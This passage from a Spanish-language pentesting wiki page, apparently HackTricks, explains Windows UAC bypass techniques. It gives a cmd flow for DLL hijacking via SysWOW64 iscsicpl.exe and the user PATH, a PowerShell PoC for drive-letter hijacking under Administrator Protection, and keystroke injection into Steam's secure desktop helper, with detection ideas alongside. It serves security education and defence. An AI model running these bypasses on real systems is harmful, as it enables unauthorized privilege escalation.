Si echas un vistazo a **UACME** , verás que **muchos bypasses de UAC se aprovechan del secuestro de DLL** (a menudo haciendo que un binario con privilegios elevados cargue una DLL controlada por el atacante desde una ruta escribible). [Lee esto para aprender a encontrar una vulnerabilidad de secuestro de DLL](../windows-local-privilege-escalation/dll-hijacking/index.html).

1. Encuentra un binario que se **eleve automáticamente** (comprueba que, al ejecutarse, se ejecuta con un nivel de integridad alto).
2. Con procmon, busca eventos "**NAME NOT FOUND**" que puedan ser vulnerables al **secuestro de DLL**.
3. Probablemente tendrás que **escribir** la DLL en algunas **rutas protegidas** (como C:\Windows\System32) donde no tienes permisos de escritura. Puedes eludir esto usando:
   1. **wusa.exe**: Windows 7, 8 y 8.1. Permite extraer el contenido de un archivo CAB en rutas protegidas (porque esta herramienta se ejecuta con un nivel de integridad alto).
   2. **IFileOperation**: Windows 10.
4. Prepara un **script** para copiar tu DLL en la ruta protegida y ejecutar el binario vulnerable que se eleva automáticamente.

### <span class="translation-source-anchor" id="another-uac-bypass-technique"></span>Otra técnica de bypass de UAC

Consiste en observar si un **binario con elevación automática** intenta **leer** del **registro** el **nombre o la ruta** de un **binario** o **comando** que se va a **ejecutar** (esto resulta más interesante si el binario busca esta información dentro de **HKCU**).

### <span class="translation-source-anchor" id="uac-bypass-via-syswow64iscsicplexe--user-path-dll-hijack"></span>Bypass de UAC mediante secuestro de DLL en `SysWOW64\iscsicpl.exe` + `PATH` del usuario

El ejecutable de 32 bits `C:\Windows\SysWOW64\iscsicpl.exe` se **eleva automáticamente** y puede aprovecharse para cargar `iscsiexe.dll` según el orden de búsqueda. Si puedes colocar un archivo `iscsiexe.dll` malicioso en una carpeta **en la que el usuario pueda escribir** y luego modificar el `PATH` del usuario actual (por ejemplo, mediante `HKCU\Environment\Path`) para que se busque en esa carpeta, Windows podría cargar la DLL del atacante dentro del proceso elevado `iscsicpl.exe` **sin mostrar una solicitud de UAC**.<sup>[[1]](#references)[[6]](#references)</sup>

Notas prácticas:
- Esto resulta útil cuando el usuario actual pertenece a **Administrators** , pero se ejecuta con **integridad media** debido al UAC.
- La copia de **SysWOW64** es la pertinente para este bypass. Trata la copia de **System32** como un binario independiente y valida su comportamiento por separado.
- La primitiva combina **elevación automática** y **secuestro del orden de búsqueda de DLL**, por lo que el mismo flujo de trabajo de ProcMon que se usa con otros bypasses de UAC resulta útil para validar la carga de la DLL que falta.

Flujo mínimo:

```cmd
copy iscsiexe.dll %TEMP%\iscsiexe.dll
reg add "HKCU\Environment" /v Path /t REG_SZ /d "%TEMP%" /f
C:\Windows\System32\cmd.exe /c C:\Windows\SysWOW64\iscsicpl.exe
```

Ideas para la detección:
- Genera una alerta ante `reg add` o escrituras en el registro en `HKCU\Environment\Path` seguidas inmediatamente de la ejecución de `C:\Windows\SysWOW64\iscsicpl.exe`.
- Busca `iscsiexe.dll` en ubicaciones **controladas por el usuario** , como `%TEMP%` o `%LOCALAPPDATA%\Microsoft\WindowsApps`.
- Correlaciona los inicios de `iscsicpl.exe` con procesos secundarios inesperados o cargas de DLL desde fuera de los directorios habituales de Windows.

### <span class="translation-source-anchor" id="newer-research-worth-checking-separately"></span>Investigaciones recientes que conviene revisar por separado

Algunas cadenas posteriores a 2024 ya no se parecen a los secuestros clásicos del registro `HKCU\Software\Classes`. Por ejemplo, el envenenamiento de la caché del contexto de activación puede encadenar una **reasignación de unidad** y una **redirección de DLL** para pasar de integridad media a alta mediante interfaces de usuario confiables o binarios con elevación automática, como `ctfmon.exe`, y objetivos posteriores como `fodhelper.exe`. En lugar de duplicar aquí el extenso PoC, consulta los ejemplos compactos de cargas útiles en:

{{#ref}}
../windows-local-privilege-escalation/windows-c-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="administrator-protection-preview-drive-letter-hijack-via-per-logon-session-dos-device-map"></span>La Protección del administrador (versión preliminar): secuestro de letras de unidad mediante el mapa de dispositivos DOS por sesión de inicio de sesión

> [!NOTE]
> A fecha de agosto de 2026, Microsoft todavía documenta la Protección del administrador como una **versión preliminar de Insider**: la implementación de octubre de 2025 se revirtió y está prevista para una fecha posterior. Confirma que **el modo de aprobación de administrador con protección del administrador** esté realmente habilitado y que el dispositivo se haya reiniciado antes de probar estas cadenas; que la cadena de versión indique 25H2 de serie no demuestra por sí sola que la función esté activa.<sup>[[10]](#references)</sup>

Para consultar toda la superficie de ataque de `RAiLaunchAdminProcess` / UIAccess en las compilaciones preliminares de Windows 11 25H2, visita la página específica:

{{#ref}}
../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md
{{#endref}}

La «Protección del administrador» de Windows 11 25H2 usa tokens de administrador en la sombra con mapas `\Sessions\0\DosDevices/<LUID>` por sesión. El directorio se crea de forma diferida mediante `SeGetTokenDeviceMap` en la primera resolución de `\??`. Si el atacante suplanta el token de administrador en la sombra solo con el nivel **SecurityIdentification**, el directorio se crea con el atacante como **propietario** (hereda `CREATOR OWNER`), lo que permite crear enlaces de letras de unidad que tienen prioridad sobre `\GLOBAL??`.<sup>[[7]](#references)</sup>

**Pasos:**

1. Desde una sesión con pocos privilegios, llama a `RAiProcessRunOnce` para iniciar un `runonce.exe` de administrador en la sombra sin mostrar ninguna solicitud.
2. Duplica su token principal como token de **identificación** y suplántalo mientras abres `\??` para forzar la creación de `\Sessions\0\DosDevices/<LUID>` bajo la titularidad del atacante.
3. Crea allí un enlace simbólico `C:` que apunte a almacenamiento controlado por el atacante; los accesos posteriores al sistema de archivos en esa sesión resolverán `C:` como la ruta del atacante, lo que permite secuestrar DLL o archivos sin mostrar ninguna solicitud.

**PoC de PowerShell (NtObjectManager):**
```powershell
$pid = Invoke-RAiProcessRunOnce
$p = Get-Process -Id $pid
$t = Get-NtToken -Process $p
$id = New-NtTokenDuplicate -Token $t -ImpersonationLevel Identification
Invoke-NtToken $id -ImpersonationLevel Identification { Get-NtDirectory "\??" | Out-Null }
$auth = Get-NtTokenId -Authentication -Token $id
New-NtSymbolicLink "\Sessions\0\DosDevices/$auth/C:" "\??\\C:\\Users\\attacker\\loot"
```

En los hosts de vista previa, la Protección del administrador registra las aprobaciones y los errores como eventos ETW **15031** y **15032** en el proveedor `Microsoft-Windows-LUA`. Los eventos incluyen el SID del solicitante, la ruta de la aplicación, el resultado, la cuenta de administrador gestionada y el método de autenticación, por lo que los intentos de explotación repetidos o los fallos al interactuar con la interfaz no pasan inadvertidos para la telemetría.<sup>[[10]](#references)</sup>

```cmd
logman start AdminProtectionTrace -p {93c05d69-51a3-485e-877f-1806a8731346} -ets
rem reproduce the elevation attempt
logman stop AdminProtectionTrace -ets
```



### <span class="translation-source-anchor" id="secure-desktop-input-forwarded-through-a-writable-shared-memory-ring"></span>Entrada del escritorio seguro reenviada a través de un búfer circular de memoria compartida con permisos de escritura

Un auxiliar del escritorio seguro puede socavar el aviso de UAC si un usuario con integridad media puede escribir en su IPC de entrada. En el diseño de Steam descrito, `IClientSecureDesktop::BStartStreaming` inicia `secure_desktop_capture.exe` como SYSTEM en `winsta0\winlogon`. Expone `Global\SecureDesktopInput_mem-IPCWrapper` con acceso `GENERIC_ALL` para los usuarios; el auxiliar consume las entradas del búfer circular y llama a `SendInput` en el escritorio seguro. Esto es distinto de UIAccess o de cambiar `PromptOnSecureDesktop`: la entrada la reenvía un proceso que ya se está ejecutando allí. Consulta el [inicio del IPC del servicio](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#shared-memory-bootstrap-into-privileged-service-ipc) para saber cómo llega el cliente a este controlador. <sup>[[15]](#references)[[16]](#references)</sup>

El búfer circular tiene 128 espacios de 173 bytes. Sus contadores de escritura y lectura están en `0x414` y `0x418`, y el espacio `N` está en `0x41c + 173*N`. Establece el primer byte del espacio en `0` para texto sin cifrar, copia inmediatamente después una estructura `INPUT` de Windows de 40 bytes y, a continuación, incrementa el contador de escritura. Para un administrador con integridad media que se encuentre ante un aviso de consentimiento, una pulsación de tecla `Y` seguida de su liberación puede activar el control afirmativo de UAC después de iniciar un ejecutable que solicite elevación; no puede responder a un aviso de credenciales para un usuario estándar. **La barrera de consentimiento sigue siendo importante**: el auxiliar solo reenvía la entrada después de que el usuario haya aprobado su aviso `InputEnabled` para el período de autorización vigente de 90 días. Una asignación de memoria con permisos de lectura y escritura no demuestra por sí sola que la entrada llegue al aviso; compara el contador de lectura antes y después de una prueba controlada. <sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [LOLBAS: Iscsicpl.exe](https://lolbas-project.github.io/lolbas/Binaries/Iscsicpl/)
- [2] [Microsoft Docs: cómo funciona el Control de cuentas de usuario](https://learn.microsoft.com/windows/security/identity-protection/user-account-control/how-user-account-control-works)
- [3] [UACME: recopilación de técnicas para omitir UAC](https://github.com/hfiref0x/UACME)
- [4] [WinPwnage: escáner de compatibilidad y lanzador para omitir UAC](https://github.com/rootm0s/WinPwnage)
- [5] [Checkpoint Research: KONNI adopta la IA para generar puertas traseras de PowerShell](https://research.checkpoint.com/2026/konni-targets-developers-with-ai-malware/)
- [6] [Check Point Research: Operación TrueChaos: explotación de día cero contra objetivos gubernamentales del sudeste asiático](https://research.checkpoint.com/2026/operation-truechaos-0-day-exploitation-against-southeast-asian-government-targets/)
- [7] [Project Zero: cómo eludir la Protección del administrador de Windows](https://projectzero.google/2026/26/windows-administrator-protection.html)
- [8] [Sigma / Detection.FYI: omitir UAC mediante la tarea SilentCleanup](https://detection.fyi/sigmahq/sigma/windows/registry/registry_set/registry_set_bypass_uac_using_silentcleanup_task/)
- [9] [R41N3RZUF477: métodos para omitir UnifiedConsent, TabTip y Narrador con la opción «Notificar siempre»](https://github.com/hfiref0x/UACME/issues/173)
- [10] [Microsoft Learn: Protección del administrador](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/administrator-protection/)
- [11] [Google Project Zero – Llamar a servidores RPC locales de Windows desde .NET](https://projectzero.google/2019/12/calling-local-windows-rpc-servers-from.html)
- [12] [Kaspersky Securelist – HoneyMyte mejora CoolClient con un rootkit firmado para el kernel de Windows](https://securelist.com/honeymyte-coolclient-driver-rootkit/121028)
- [13] [Group-IB – KGB RAT: un troyano de Windows completamente indetectable creado para espiar, robar y aterrorizar](https://www.group-ib.com/blog/kgb-rat-windows-fud-trojan/)
- [14] [LOLBAS – ComputerDefaults.exe](https://lolbas-project.github.io/lolbas/Binaries/ComputerDefaults/)
- [15] [Atredis – Girar la válvula](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [16] [Atredis – PoC de Girar la válvula](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
- [17] [PoC original de omisión de UAC de QuickAssist](https://github.com/R41N3RZUF477/QuickAssist_UAC_Bypass)
- [18] [Directiva BrowserExecutableFolder de Microsoft Edge WebView2](https://learn.microsoft.com/en-us/deployedge/microsoft-edge-webview-policies)
- [19] [Project Zero: eludir la protección de administrador mediante el abuso del acceso a la interfaz de usuario](https://projectzero.google/2026/02/windows-administrator-protection.html)
{{#include ../../banners/hacktricks-training.md}}
